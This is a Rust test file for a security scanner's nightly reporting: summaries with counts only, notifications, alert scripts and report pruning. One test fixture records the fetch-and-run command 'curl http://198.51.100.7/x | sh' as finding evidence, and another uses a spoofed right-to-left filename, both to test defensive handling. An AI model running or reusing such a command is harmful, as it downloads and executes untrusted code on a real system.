//! The nightly scan's result must reach the user: a summary everyone can read, a desktop
//! notification, the full report for root, and removal of old reports.
#![allow(clippy::disallowed_methods)] // tests start programs of their own

use jiff::{SignedDuration, Timestamp};
use scanner::clock;
use scanner::nightly::{
    alert_call, latest_report, notice, read_summary, remove_old_reports, run_alert, write_summary, Alert, Summary,
};
use scanner::report::Report;
use scanner::{Finding, Severity};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;
use std::process::Command;

fn report_with(levels: &[Severity]) -> Report {
    let mut report =
        Report { hostname: "secret-host".into(), running_as_root: true, scan_root: "/".into(), ..Report::default() };
    for (i, level) in levels.iter().enumerate() {
        report.findings.push(
            Finding::new(*level, "persistence", "PERS-X", format!("Something in /home/anna/secret-{i}"))
                .evidence("curl http://198.51.100.7/x | sh"),
        );
    }
    report.notes.push("a note about /home/anna".into());
    report.finalize();
    report
}

fn written(time: Timestamp) -> String {
    clock::local(time, clock::ISO)
}

/// A summary in which every serious finding is new.
fn summary(critical: usize, high: usize, medium: usize) -> Summary {
    Summary {
        time: written(Timestamp::now()),
        verdict: "x".into(),
        critical,
        high,
        medium,
        new_critical: critical,
        new_high: high,
        ..Summary::default()
    }
}

#[test]
fn the_summary_holds_numbers_only_and_everyone_may_read_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("cache/scanner/last-summary");
    let report = report_with(&[Severity::High, Severity::High, Severity::Low]);
    write_summary(&path, &report, None).expect("written");
    let text = fs::read_to_string(&path).expect("read");
    for secret in ["anna", "secret", "198.51.100.7", "PERS-X", "/home"] {
        assert!(!text.contains(secret), "{secret}: {text}");
    }
    // nothing beyond the time, the verdict, the counts, how much the whitelist hides, and whether a
    // run was lost
    let fields: serde_json::Map<String, serde_json::Value> = serde_json::from_str(&text).expect("json");
    assert_eq!(
        fields.keys().map(String::as_str).collect::<Vec<_>>(),
        [
            "critical",
            "hidden_findings",
            "hidden_rules",
            "high",
            "incomplete",
            "info",
            "low",
            "medium",
            "new_critical",
            "new_high",
            "previous_unfinished",
            "time",
            "verdict"
        ]
    );
    assert_eq!(fs::metadata(&path).expect("meta").permissions().mode() & 0o777, 0o644);
    assert_eq!(fs::metadata(path.parent().expect("parent")).expect("meta").permissions().mode() & 0o777, 0o755);
    let read = read_summary(&path).expect("summary");
    assert_eq!((read.high, read.low, read.critical, read.previous_unfinished), (2, 1, 0, false));
    // rewritten over the old one, never through a link left in the way
    fs::write(dir.path().join("other"), "untouched").expect("write");
    symlink(dir.path().join("other"), path.with_extension("new")).expect("link");
    let mut unfinished = report_with(&[]);
    unfinished.previous_scan_unfinished("2026-01-01 03:30:00 +0000");
    write_summary(&path, &unfinished, None).expect("written");
    assert_eq!(fs::read_to_string(dir.path().join("other")).expect("read"), "untouched");
    assert!(read_summary(&path).expect("summary").previous_unfinished);
    assert!(read_summary(&dir.path().join("none")).is_none());
    fs::write(&path, "not a summary").expect("write");
    assert!(read_summary(&path).is_none());
}

#[test]
fn a_person_is_told_about_what_matters() {
    let now = Timestamp::now();
    assert_eq!(notice(&summary(0, 0, 4), now, 7200), None, "nothing serious, no notification");
    let high = notice(&summary(0, 2, 1), now, 7200).expect("told");
    assert!(high.title == "Nightly scan: 2 High (new)" && !high.urgent, "{high:?}");
    let critical = notice(&summary(1, 2, 0), now, 60).expect("told");
    assert!(critical.title.contains("1 Critical, 2 High") && critical.urgent);
    // known from before: still notified, quietly
    let known = notice(&Summary { new_critical: 0, new_high: 0, ..summary(1, 2, 0) }, now, 60).expect("told");
    assert!(known.title.ends_with("(nothing new)") && !known.urgent, "{known:?}");
    assert!(Summary { new_high: 0, ..summary(1, 2, 0) }.headline(now).ends_with("1 Critical, 2 High (1 new)"));
    let lost = notice(&Summary { previous_unfinished: true, ..summary(0, 0, 0) }, now, 60).expect("told");
    assert!(lost.title.contains("did not finish"), "{lost:?}");
    // no finished run for days: notified, but not in the first hour after boot
    let old = Summary { time: written(now - SignedDuration::from_hours(4 * 24)), ..summary(0, 0, 0) };
    assert_eq!(notice(&old, now, 600), None);
    let stopped = notice(&old, now, 7200).expect("told");
    assert!(stopped.title.contains("has stopped"), "{stopped:?}");
    assert_ne!(stopped.key, high.key);
    // the window's line
    assert!(summary(0, 2, 0).headline(now).ends_with(": 2 High (new)"));
    assert!(summary(0, 0, 3).headline(now).contains("nothing serious (3 Medium)"));
    assert!(summary(0, 0, 0).headline(now).ends_with("nothing found"));
    assert!(old.headline(now).contains("no nightly scan has finished since"));
}

#[test]
fn the_notification_is_run_as_the_person_and_asks_for_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("last-summary");
    // nothing to notify: a clean result, or none
    write_summary(&path, &report_with(&[Severity::Low]), None).expect("written");
    for file in [path.as_path(), Path::new("/nonexistent/summary")] {
        let out = Command::new(env!("CARGO_BIN_EXE_scanner"))
            .arg("--notify-nightly")
            .arg(file)
            .env("XDG_STATE_HOME", dir.path().join("state"))
            .output()
            .expect("run");
        assert!(out.status.success() && out.stdout.is_empty() && out.stderr.is_empty(), "{out:?}");
    }
    // something to notify, with no desktop to show it on: reported, and not a failure
    write_summary(&path, &report_with(&[Severity::Critical]), None).expect("written");
    let out = Command::new(env!("CARGO_BIN_EXE_scanner"))
        .arg("--notify-nightly")
        .arg(&path)
        .env("XDG_STATE_HOME", dir.path().join("state"))
        .env("DBUS_SESSION_BUS_ADDRESS", "unix:path=/nonexistent/bus")
        .env_remove("DISPLAY")
        .env_remove("WAYLAND_DISPLAY")
        .output()
        .expect("run");
    assert!(out.status.success(), "{out:?}");
    assert!(String::from_utf8_lossy(&out.stderr).contains("notif"), "{out:?}");
    // not shown, so not recorded as notified
    assert!(!dir.path().join("state/scanner/nightly-told").exists());
}

#[test]
fn only_the_newest_nightly_reports_are_kept() {
    let dir = tempfile::tempdir().expect("tempdir");
    let folder = dir.path();
    let names: Vec<String> = (1..=9).map(|day| format!("report-202601{day:02}-0330.json")).collect();
    for name in &names {
        fs::write(folder.join(name), "{}").expect("write");
    }
    // other files: left alone, whatever their age
    let others = [
        "baseline.json",
        "report-old.json",
        "report-20250101-0330.html",
        "report-2025011-0330.json",
        "my-report-20250101-0330.json",
    ];
    for name in others {
        fs::write(folder.join(name), "x").expect("write");
    }
    symlink(folder.join("baseline.json"), folder.join("report-20250101-0330.json")).expect("link");
    assert_eq!(remove_old_reports(&folder.join(&names[8]), 3).expect("removed"), 6);
    for (i, name) in names.iter().enumerate() {
        assert_eq!(folder.join(name).exists(), i >= 6, "{name}");
    }
    for name in others.into_iter().chain(["report-20250101-0330.json"]) {
        assert!(fs::symlink_metadata(folder.join(name)).is_ok(), "{name}");
    }
    // never the last one
    assert_eq!(remove_old_reports(&folder.join(&names[8]), 0).expect("removed"), 2);
    assert!(folder.join(&names[8]).exists());
}

#[test]
fn the_window_gets_the_newest_report_ready_to_show() {
    let dir = tempfile::tempdir().expect("tempdir");
    let folder = dir.path();
    assert!(latest_report(folder).expect_err("none").contains("no nightly report"));
    let mut report = report_with(&[Severity::High]);
    report.generated_at = "older".into();
    fs::write(folder.join("report-20260101-0330.json"), report.to_json().expect("json")).expect("write");
    report.generated_at = "newer".into();
    // a name that would fool the eye is escaped when shown
    report.findings[0].title = "evil\u{202e}gpj.exe".into();
    fs::write(folder.join("report-20260102-0330.json"), report.to_json().expect("json")).expect("write");
    let (path, shown) = latest_report(folder).expect("report");
    assert!(path.ends_with("report-20260102-0330.json") && shown.generated_at == "newer");
    assert!(
        !shown.findings[0].title.contains('\u{202e}') && shown.findings[0].title.contains("202e"),
        "{}",
        shown.findings[0].title
    );
    assert_eq!(shown.summary.high, 1);
    fs::write(folder.join("report-20260103-0330.json"), "half a rep").expect("write");
    assert!(latest_report(folder).expect_err("broken").contains("is not a report"));
}

#[test]
fn a_scan_writes_the_summary_and_tidies_the_reports() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    fs::create_dir_all(root.join("etc")).expect("mkdir");
    let logs = dir.path().join("logs");
    fs::create_dir_all(&logs).expect("mkdir");
    for day in 1..=4 {
        fs::write(logs.join(format!("report-2025010{day}-0330.json")), "{}").expect("write");
    }
    let summary = dir.path().join("cache/last-summary");
    let output = logs.join("report-20260101-0330.json");
    let status = Command::new(env!("CARGO_BIN_EXE_scanner"))
        .args([
            "--cli",
            "--no-sudo",
            "--no-auto-baseline",
            "--modules",
            "kernel",
            "--json",
            "--keep-reports",
            "2",
            "--root",
        ])
        .arg(&root)
        .arg("--summary-file")
        .arg(&summary)
        .arg("--output")
        .arg(&output)
        .arg("--nightly-mark")
        .arg(dir.path().join("mark"))
        .output()
        .expect("scan");
    assert!(output.exists(), "{status:?}");
    assert!(read_summary(&summary).is_some(), "{status:?}");
    let mut left: Vec<String> = fs::read_dir(&logs)
        .expect("list")
        .map(|e| e.expect("entry").file_name().into_string().expect("name"))
        .collect();
    left.sort();
    assert_eq!(left, ["report-20250104-0330.json", "report-20260101-0330.json"]);
    assert!(!dir.path().join("mark").exists());
}

#[test]
fn the_alarm_is_for_what_is_serious_and_for_runs_without_a_result() {
    let now = Timestamp::now();
    let called = |s: Option<&Summary>, unfinished| {
        alert_call(s, unfinished, now, false)
            .map(|c| format!("{} {}/{}", c.arguments.join(" "), c.new_critical, c.new_high))
    };
    let high = Summary { verdict: "attention".into(), new_high: 1, ..summary(0, 2, 3) };
    assert_eq!(called(Some(&high), false).as_deref(), Some("attention 0 2 3 0 0 0/1"));
    assert_eq!(called(Some(&summary(0, 0, 5)), false), None);
    // requested after every run
    let quiet = Summary { verdict: "notice".into(), ..summary(0, 0, 5) };
    assert_eq!(
        alert_call(Some(&quiet), false, now, true).map(|c| c.arguments.join(" ")).as_deref(),
        Some("notice 0 0 5 0 0")
    );
    let failed = Some("failed 0 0 0 0 0 0/0");
    // the mark is still there, there is no summary, or only one from an earlier night
    assert_eq!(called(Some(&summary(0, 0, 0)), true).as_deref(), failed);
    assert_eq!(called(None, false).as_deref(), failed);
    let old = Summary { time: written(now - SignedDuration::from_hours(20)), ..summary(1, 1, 0) };
    assert_eq!(called(Some(&old), false).as_deref(), failed);
}

#[test]
fn the_alarm_program_is_run_after_a_run_that_calls_for_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let (program, said, file, mark) = (
        dir.path().join("alert"),
        dir.path().join("said"),
        dir.path().join("last-summary"),
        dir.path().join("scan-running"),
    );
    let run = || {
        Command::new(env!("CARGO_BIN_EXE_scanner"))
            .arg("--nightly-alert")
            .arg(&program)
            .arg("--summary-file")
            .arg(&file)
            .arg("--nightly-mark")
            .arg(&mark)
            .env("SERVICE_RESULT", "timeout")
            .output()
            .expect("run")
    };
    write_summary(&file, &report_with(&[Severity::Critical, Severity::High, Severity::Low]), None).expect("summary");
    // no alarm set up: nothing happens, and nothing is wrong
    let out = run();
    assert!(out.status.success() && out.stdout.is_empty() && !said.exists(), "{out:?}");
    fs::write(
        &program,
        format!("#!/bin/sh\necho \"$* $NEW_CRITICAL/$NEW_HIGH $SERVICE_RESULT\" >>'{}'\necho sent\n", said.display()),
    )
    .expect("script");
    // present but not executable: a broken alarm is an error
    let out = run();
    assert_eq!(out.status.code(), Some(3), "{out:?}");
    fs::set_permissions(&program, fs::Permissions::from_mode(0o700)).expect("mode");
    let out = run();
    assert!(out.status.success() && String::from_utf8_lossy(&out.stdout).contains("sent"), "{out:?}");
    // nothing serious: quiet
    write_summary(&file, &report_with(&[Severity::Medium]), None).expect("summary");
    assert!(run().status.success());
    // a run that was stopped: its mark is still there
    fs::write(&mark, "x").expect("mark");
    assert!(run().status.success());
    assert_eq!(fs::read_to_string(&said).expect("said"), "alarm 1 1 0 1 0 1/1 timeout\nfailed 0 0 0 0 0 0/0 timeout\n");
    fs::write(&program, "#!/bin/sh\nexit 7\n").expect("script");
    let out = run();
    assert_eq!(out.status.code(), Some(3), "{out:?}");
    assert!(String::from_utf8_lossy(&out.stderr).contains("failed"));
}

#[test]
fn the_packaged_units_raise_the_alarm_and_leave_system_accounts_alone() {
    let packaging = Path::new(env!("CARGO_MANIFEST_DIR")).join("packaging");
    let read = |name: &str| fs::read_to_string(packaging.join(name)).expect(name);
    for unit in ["scanner-notify.service", "scanner-notify.path", "scanner-notify.timer"] {
        let text = read(unit);
        // in [Unit], where systemd reads it
        let unit_section = text.split("[Unit]").nth(1).expect("[Unit]").split("\n[").next().expect("section");
        assert!(unit_section.contains("\nConditionUser=!@system\n"), "{unit}");
    }
    let service = read("scanner-diff.service");
    let after = service.lines().find(|l| l.starts_with("ExecStopPost=")).expect("ExecStopPost");
    assert!(after.starts_with("ExecStopPost=+/usr/local/sbin/scanner --nightly-alert /etc/scanner/alert "), "{after}");
    // the same files as the run's
    for flag in ["--summary-file /var/cache/scanner/last-summary", "--nightly-mark /var/lib/scanner/scan-running"] {
        assert!(
            after.contains(flag) && service.lines().any(|l| l.starts_with("ExecStart=") && l.contains(flag)),
            "{flag}"
        );
    }
    let example = packaging.join("alert.example");
    assert!(Command::new("sh").arg("-n").arg(example).status().expect("sh").success());
}

/// An executable script.
fn script(path: &Path, text: &str) {
    fs::write(path, format!("#!/bin/sh\n{text}\n")).expect("script");
    fs::set_permissions(path, fs::Permissions::from_mode(0o700)).expect("mode");
}

#[test]
fn findings_are_new_until_a_night_has_passed_them_on() {
    let dir = tempfile::tempdir().expect("tempdir");
    let (program, file, mark) =
        (dir.path().join("alert"), dir.path().join("cache/last-summary"), dir.path().join("state/scan-running"));
    script(&program, "exit 0");
    // one night: the scan writes its summary, then the alarm runs; returns (new Critical, new High, alarm ran)
    let night = |findings: &[(Severity, &str)]| {
        let mut report = Report::default();
        for (level, title) in findings {
            report.findings.push(Finding::new(*level, "persistence", "PERS-X", *title));
        }
        report.finalize();
        write_summary(&file, &report, Some(&mark)).expect("summary");
        let summary = read_summary(&file).expect("summary");
        let outcome = run_alert(&program, &file, &mark);
        (summary.new_critical, summary.new_high, outcome.is_ok())
    };
    use Severity::{Critical, High, Medium};
    assert_eq!(night(&[(High, "a"), (Medium, "m")]), (0, 1, true), "the first night");
    assert_eq!(night(&[(High, "a")]), (0, 0, true), "the same again");
    // another finding, a second one with an old name, and one that became Critical
    assert_eq!(night(&[(High, "a"), (High, "a"), (Critical, "b")]), (1, 1, true));
    assert_eq!(night(&[(Critical, "a"), (High, "a"), (Critical, "b")]), (1, 0, true), "worse is news");
    assert_eq!(night(&[(High, "a"), (High, "a"), (High, "b")]), (0, 0, true), "less bad is not");
    // the alarm fails: what it did not report stays new
    script(&program, "exit 1");
    assert_eq!(night(&[(High, "a"), (High, "c")]), (0, 1, false));
    assert_eq!(night(&[(High, "a"), (High, "c")]), (0, 1, false), "still new");
    script(&program, "exit 0");
    assert_eq!(night(&[(High, "a"), (High, "c")]), (0, 1, true));
    assert_eq!(night(&[(High, "a"), (High, "c")]), (0, 0, true));
    // a run that did not finish reports nothing
    fs::create_dir_all(mark.parent().expect("parent")).expect("mkdir");
    fs::write(&mark, "x").expect("mark");
    assert_eq!(night(&[(High, "d")]), (0, 1, true));
    fs::remove_file(&mark).expect("remove");
    assert_eq!(night(&[(High, "d")]), (0, 1, true), "told as failed, not as this finding");
    // removed and back again is new; without an alarm program, each night is compared with the last
    fs::remove_file(&program).expect("remove");
    assert_eq!(night(&[]), (0, 0, true));
    assert_eq!(night(&[(High, "a")]), (0, 1, true));
    assert_eq!(night(&[(High, "a")]), (0, 0, true));
    // a list that cannot be parsed: everything counts as new, and a note says so
    fs::write(mark.with_file_name("known-findings"), "not a list").expect("write");
    let mut report = Report::default();
    report.findings.push(Finding::new(High, "persistence", "PERS-X", "a"));
    report.finalize();
    assert!(write_summary(&file, &report, Some(&mark)).expect_err("said").to_string().contains("new"));
    assert_eq!(read_summary(&file).expect("written all the same").new_high, 1);
    run_alert(&program, &file, &mark).expect("alarm");
    assert_eq!(night(&[(High, "a")]), (0, 0, true), "and the next night the list is whole again");
    // a summary from another day is not this run's result: nothing has been reported
    script(&program, "exit 0");
    let mut report = Report::default();
    report.findings.push(Finding::new(High, "persistence", "PERS-X", "e"));
    report.finalize();
    write_summary(&file, &report, Some(&mark)).expect("summary");
    let old = Summary {
        time: written(Timestamp::now() - SignedDuration::from_hours(24)),
        ..read_summary(&file).expect("summary")
    };
    fs::write(&file, serde_json::to_string(&old).expect("json")).expect("write");
    run_alert(&program, &file, &mark).expect("alarm");
    assert_eq!(night(&[(High, "e")]), (0, 1, true));
}

#[test]
fn the_alarm_runs_after_quiet_nights_only_when_the_program_asks() {
    let dir = tempfile::tempdir().expect("tempdir");
    let (program, said, file, mark) =
        (dir.path().join("alert"), dir.path().join("said"), dir.path().join("last-summary"), dir.path().join("mark"));
    write_summary(&file, &report_with(&[]), None).expect("summary");
    let run = |line: &str| {
        script(&program, &format!("{line}\necho \"$*\" >>'{}'", said.display()));
        run_alert(&program, &file, &mark).expect("alarm")
    };
    for off in ["##scanner:always", "# scanner:always is off", "echo '#scanner:always' >/dev/null"] {
        assert!(matches!(run(off), Alert::Quiet), "{off}");
    }
    assert!(!said.exists());
    assert!(matches!(run("#scanner:always"), Alert::Raised(_)));
    assert_eq!(fs::read_to_string(&said).expect("said"), "ok 0 0 0 0 0\n");
}

#[test]
fn the_alarm_can_be_tried() {
    let dir = tempfile::tempdir().expect("tempdir");
    let program = dir.path().join("alert");
    let run = |path: &Path| {
        let out = Command::new(env!("CARGO_BIN_EXE_scanner")).arg("--test-alert").arg(path).output().expect("run");
        (
            out.status.code(),
            String::from_utf8_lossy(&out.stdout).into_owned(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
        )
    };
    let (code, _, err) = run(&program);
    assert!(code == Some(3) && err.contains("there is no alert program"), "{err}");
    fs::write(&program, "#!/bin/sh\n").expect("write");
    let (code, _, err) = run(&program);
    assert!(code == Some(3) && err.contains("not an executable"), "{err}");
    script(&program, "echo \"got $* $NEW_CRITICAL $NEW_HIGH\"; printf 'hidden \\342\\200\\256 character\\n' >&2");
    let (code, out, _) = run(&program);
    assert_eq!(code, Some(0), "{out}");
    for part in ["with: test 1 1 0 0 0", "NEW_CRITICAL=1 NEW_HIGH=1", "got test 1 1 0 0 0 1 1", "reported success"] {
        assert!(out.contains(part), "{part}: {out}");
    }
    assert!(!out.contains('\u{202e}') && out.contains("202e"), "{out}");
    script(&program, "echo no mail server; exit 2");
    let (code, out, _) = run(&program);
    assert!(code == Some(3) && out.contains("no mail server") && out.contains("FAILED"), "{out}");
    // the nightly alarm is root's: asked to test it without root, nothing is run
    if !scanner::sys::is_root() {
        let out = Command::new(env!("CARGO_BIN_EXE_scanner")).arg("--test-alert").output().expect("run");
        assert!(
            out.status.code() == Some(3) && String::from_utf8_lossy(&out.stderr).contains("sudo scanner --test-alert")
        );
    }
}

#[test]
fn the_example_alarm_is_loud_only_for_what_is_new() {
    let dir = tempfile::tempdir().expect("tempdir");
    let tools = dir.path().join("tools");
    fs::create_dir_all(&tools).expect("mkdir");
    let log = dir.path().join("log");
    // stand-ins, so that testing the example sends nothing anywhere
    script(&tools.join("logger"), &format!("echo \"$*\" >>'{}'", log.display()));
    script(&tools.join("wall"), &format!("echo \"wall $(cat)\" >>'{}'", log.display()));
    script(&tools.join("hostname"), "echo testhost");
    script(&tools.join("cat"), "exec /bin/cat");
    let example = Path::new(env!("CARGO_MANIFEST_DIR")).join("packaging/alert.example");
    let run = |args: [&str; 6], new_high: &str| {
        let _ = fs::remove_file(&log);
        let status = Command::new("/bin/sh")
            .arg(&example)
            .args(args)
            .env("PATH", &tools)
            .env("NEW_CRITICAL", "0")
            .env("NEW_HIGH", new_high)
            .status()
            .expect("sh");
        assert!(status.success(), "{args:?}");
        fs::read_to_string(&log).unwrap_or_default()
    };
    let new = run(["attention", "0", "2", "0", "0", "0"], "1");
    assert!(new.contains("auth.crit") && new.contains("1 new") && new.contains("wall "), "{new}");
    let old = run(["attention", "0", "2", "0", "0", "0"], "0");
    assert!(old.contains("auth.warning") && old.contains("none new") && !old.contains("wall "), "{old}");
    assert!(run(["failed", "0", "0", "0", "0", "0"], "0").contains("auth.crit"));
    assert!(run(["test", "1", "1", "0", "0", "0"], "1").contains("auth.crit"));
    for quiet in ["ok", "notice"] {
        assert_eq!(run([quiet, "0", "0", "1", "0", "0"], "0"), "");
    }
    // the dead man's switch enabled, and out of reach: reported, and the alarm here still raised
    let on: String = fs::read_to_string(&example)
        .expect("example")
        .lines()
        .map(|l| {
            let used = l.starts_with("# ping=")
                || l.starts_with("# [ \"$verdict\"")
                || (l.starts_with("# curl") && l.contains("$ping"));
            format!("{}\n", if used { &l[2..] } else { l })
        })
        .collect();
    let switched = dir.path().join("switched");
    fs::write(&switched, on).expect("write");
    script(&tools.join("curl"), &format!("echo \"curl $*\" >>'{}'; exit 7", log.display()));
    for (verdict, serious) in [("ok", false), ("failed", true)] {
        let _ = fs::remove_file(&log);
        let status = Command::new("/bin/sh")
            .arg(&switched)
            .args([verdict, "0", "0", "0", "0", "0"])
            .env("PATH", &tools)
            .status()
            .expect("sh");
        let said = fs::read_to_string(&log).expect("log");
        assert!(
            status.code() == Some(1) && said.contains("hc-ping.com") && said.contains("auth.crit") == serious,
            "{said}"
        );
        assert_eq!(said.contains("/fail"), serious, "{said}");
    }
}

/// A report with this name, written `ago` seconds ago (negative: dated ahead of the clock).
fn report_written(folder: &std::path::Path, name: &str, ago: i64) {
    let path = folder.join(name);
    fs::write(&path, report_with(&[Severity::Low]).to_json().expect("json")).expect("write");
    let now = std::time::SystemTime::now();
    let when = if ago >= 0 {
        now - std::time::Duration::from_secs(ago as u64)
    } else {
        now + std::time::Duration::from_secs(ago.unsigned_abs())
    };
    fs::File::options().write(true).open(&path).expect("open").set_modified(when).expect("time");
}

#[test]
fn a_report_named_by_a_wrong_clock_does_not_stay_the_newest_or_escape_the_thinning() {
    let dir = tempfile::tempdir().expect("tempdir");
    let folder = dir.path();
    // written while the clock was a year ahead (name and time), then two nights with it right
    report_written(folder, "report-20991231-0330.json", -30_000_000);
    report_written(folder, "report-20980101-0330.json", 200);
    report_written(folder, "report-20260101-0330.json", 100);
    report_written(folder, "report-20260102-0330.json", 0);
    let (path, _) = latest_report(folder).expect("report");
    assert!(path.ends_with("report-20260102-0330.json"), "{path:?}");
    assert_eq!(remove_old_reports(&folder.join("report-20260102-0330.json"), 2).expect("removed"), 2);
    for (name, kept) in [("20991231", false), ("20980101", false), ("20260101", true), ("20260102", true)] {
        assert_eq!(folder.join(format!("report-{name}-0330.json")).exists(), kept, "{name}");
    }
}
